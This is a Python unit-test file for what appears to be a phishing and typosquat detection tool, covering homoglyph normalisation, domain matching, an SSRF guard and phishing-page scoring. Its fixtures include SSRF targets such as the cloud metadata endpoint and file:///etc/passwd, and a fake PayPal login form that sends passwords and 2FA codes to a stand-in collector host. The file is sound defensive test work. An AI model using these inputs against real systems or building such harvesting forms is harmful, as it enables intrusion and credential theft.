"""Unit tests for discovery wrappers, UTS #39 normalization, noise filtering, SSRF guard, and scoring."""

from __future__ import annotations

from pathlib import Path

import pytest

from copymaster.core.models import DomainSnapshot
from copymaster.core.schemas import ASNInfo, DNSRecords, NoiseClassification, RDAPInfo, TriageVerdict
from copymaster.discovery.ct_stream import BrandDomainMatcher, BrandWatchTarget
from copymaster.discovery.dnstwist_wrapper import generate_dnstwist_candidates
from copymaster.discovery.normalize import (
    AhoCorasickMatcher,
    confusable_skeleton,
    has_mixed_script_or_idn,
    to_punycode,
)
from copymaster.discovery.nrd_importer import match_nrd_file
from copymaster.enrichment.noise_filter import NoiseFilter
from copymaster.inspection.similarity import analyze_dom, compute_simhash_similarity
from copymaster.inspection.ssrf import SSRFBlockedError, is_ip_public, validate_url_safe
from copymaster.triage.scoring import compute_composite_score, compute_pre_score, diff_lifecycle_snapshot


def test_confusable_skeleton_and_punycode():
    # Cyrillic 'а' (U+0430) inside pаypal.com
    cyrillic_paypal = "p\u0430ypal.com"
    assert confusable_skeleton(cyrillic_paypal) == "paypal.com"
    assert has_mixed_script_or_idn(cyrillic_paypal) is True
    puny = to_punycode(cyrillic_paypal)
    assert puny.startswith("xn--")


def test_aho_corasick_and_ct_matcher():
    ac = AhoCorasickMatcher()
    ac.add_pattern("paypal", 1)
    ac.add_pattern("stripe", 2)
    hits = ac.search("secure-paypal-login-2026.xyz")
    assert ("paypal", 1) in hits

    target = BrandWatchTarget(
        brand_id=1,
        name="PayPal",
        primary_domain="paypal.com",
        keywords=("paypal",),
        allowlist_domains=frozenset({"paypal.com", "paypal.me"}),
    )
    matcher = BrandDomainMatcher([target])

    # Combosquatting via CT event
    ct_event = {
        "message_type": "certificate_update",
        "data": {
            "leaf_cert": {
                "all_domains": [
                    "paypal.com",
                    "paypal-verify-account.xyz",
                    "p\u0430ypal.com",
                    "paypall.com",
                    "unrelated-bakery.org",
                ],
                "issuer": {"O": "Let's Encrypt"},
            }
        },
    }
    matches = matcher.match_ct_event(ct_event)
    by_domain = {m.domain: m for m in matches}
    assert "paypal.com" not in by_domain
    assert "unrelated-bakery.org" not in by_domain
    assert by_domain["paypal-verify-account.xyz"].fuzzer == "ct-combosquat"
    assert by_domain["p\u0430ypal.com"].fuzzer == "ct-homoglyph"
    assert by_domain["paypall.com"].fuzzer == "ct-combosquat" or by_domain["paypall.com"].fuzzer == "ct-typosquat"
    assert by_domain["paypal-verify-account.xyz"].tls_issuer == "Let's Encrypt"


def test_dnstwist_wrapper_generates_expected_mutations():
    candidates = generate_dnstwist_candidates("paypal.com", brand_id=1, max_candidates=250)
    assert len(candidates) > 50
    fuzzers = {c.fuzzer for c in candidates}
    assert "original" not in fuzzers
    assert "*original" not in fuzzers
    assert any(f in fuzzers for f in ("homoglyph", "addition", "bitsquatting", "omission", "hyphenation"))
    assert all(c.punycode != "paypal.com" for c in candidates)


def test_nrd_file_matcher(tmp_path: Path):
    feed = tmp_path / "nrd.csv"
    feed.write_text("domain\npaypal-billing-update.top\nrandomsite.com\npaypa1.com\n", encoding="utf-8")
    target = BrandWatchTarget(
        brand_id=7,
        name="PayPal",
        primary_domain="paypal.com",
        keywords=("paypal",),
        allowlist_domains=frozenset({"paypal.com"}),
    )
    hits = match_nrd_file(feed, BrandDomainMatcher([target]))
    matched_names = {h.domain for h in hits}
    assert "paypal-billing-update.top" in matched_names
    assert "paypa1.com" in matched_names
    assert "randomsite.com" not in matched_names


def test_noise_filter_suppresses_markmonitor_and_parking():
    nf = NoiseFilter()

    # Exact case visible in user screenshot: paipal.com -> bh.markmonitor.com
    markmonitor_res = nf.classify(
        domain="paipal.com",
        dns_records=DNSRecords(is_registered=True, a=["3.33.139.32"], mx=["bh.markmonitor.com"]),
        rdap=RDAPInfo(registrar="MarkMonitor Inc."),
    )
    assert markmonitor_res.category == "benign_defensive"

    # Exact case visible in user screenshot: payp-al.com -> park-mx.above.com
    parked_res = nf.classify(
        domain="payp-al.com",
        dns_records=DNSRecords(is_registered=True, a=["103.224.182.251"], mx=["park-mx.above.com"]),
    )
    assert parked_res.category == "parked"

    # Active suspicious domain with Mailgun MX
    suspicious_res = nf.classify(
        domain="xn--pypal-4ve.com",
        dns_records=DNSRecords(is_registered=True, a=["185.199.108.153"], mx=["mxa.mailgun.org"]),
        asn=ASNInfo(asn="AS54113"),
    )
    assert suspicious_res.category == "unknown"


def test_ssrf_guard_blocks_internal_and_metadata_targets():
    assert is_ip_public("1.1.1.1") is True
    assert is_ip_public("127.0.0.1") is False
    assert is_ip_public("169.254.169.254") is False
    assert is_ip_public("10.0.0.5") is False
    assert is_ip_public("192.168.1.1") is False
    assert is_ip_public("100.64.0.1") is False

    for bad_url in (
        "http://127.0.0.1:8000/admin",
        "http://169.254.169.254/latest/meta-data/",
        "http://localhost/secret",
        "file:///etc/passwd",
    ):
        with pytest.raises(SSRFBlockedError):
            validate_url_safe(bad_url, allow_private=False)

    # Explicitly allowed in isolated test harnesses
    assert validate_url_safe("http://127.0.0.1:8080/", allow_private=True) == ["127.0.0.1"]


def test_scoring_and_lifecycle_diff():
    prev = DomainSnapshot(
        candidate_id=1,
        dns_fingerprint="abc",
        dns_a=[],
        dns_mx=[],
        dns_ns=["ns1.sedoparking.com"],
        tls_issuer=None,
        noise_category="parked",
    )
    curr_dns = DNSRecords(is_registered=True, a=["185.199.108.153"], mx=["mxa.mailgun.org"], txt=["v=spf1 include:mailgun.org ~all"])
    events = diff_lifecycle_snapshot(
        previous=prev,
        current_dns=curr_dns,
        current_noise=NoiseClassification(category="unknown"),
        current_tls_issuer="Let's Encrypt",
    )
    event_names = {e["event"] for e in events}
    assert {"newly_resolved_ip", "mx_added", "parked_to_active", "tls_cert_issued"}.issubset(event_names)

    pre_score, breakdown = compute_pre_score(
        domain="p\u0430ypal.com",
        fuzzer="cyrillic",
        discovery_source="ct_stream",
        dns_records=curr_dns,
        rdap=RDAPInfo(age_days=3),
        noise=NoiseClassification(category="unknown"),
        lifecycle_events=events,
        tls_issuer="Let's Encrypt",
    )
    assert pre_score >= 80
    assert "idn_homoglyph" in breakdown

    final_score, status, _ = compute_composite_score(
        pre_score=pre_score,
        pre_breakdown=breakdown,
        visual_similarity=0.91,
        dom_similarity=0.85,
        has_password_field=True,
        vlm_verdict=TriageVerdict(
            verdict="confirmed_phishing",
            impersonated_brand="PayPal",
            credential_harvesting_intent=True,
            visual_impersonation_detected=True,
            confidence=0.95,
            reasoning=["Cloned PayPal login page on Cyrillic homoglyph domain."],
            recommended_action="initiate_takedown",
        ),
    )
    assert final_score >= 95
    assert status == "confirmed_phishing"


def test_dom_analysis_detects_login_otp_and_external_form():
    html = """
    <html><head><title>PayPal Security Login</title></head>
    <body>
      <h1>Log in to PayPal</h1>
      <form action="https://evil-collector.xyz/steal" method="post">
        <input type="email" name="email" />
        <input type="password" name="password" />
        <input type="text" name="otp_code" placeholder="Enter 2FA verification code" />
      </form>
    </body></html>
    """
    dom = analyze_dom(html, "https://paypal-verify.top/signin")
    assert dom.title == "PayPal Security Login"
    assert dom.has_password_field is True
    assert dom.has_otp_field is True
    assert dom.external_form_actions == ["https://evil-collector.xyz/steal"]
    assert compute_simhash_similarity(dom.dom_simhash, dom.dom_simhash) == 1.0
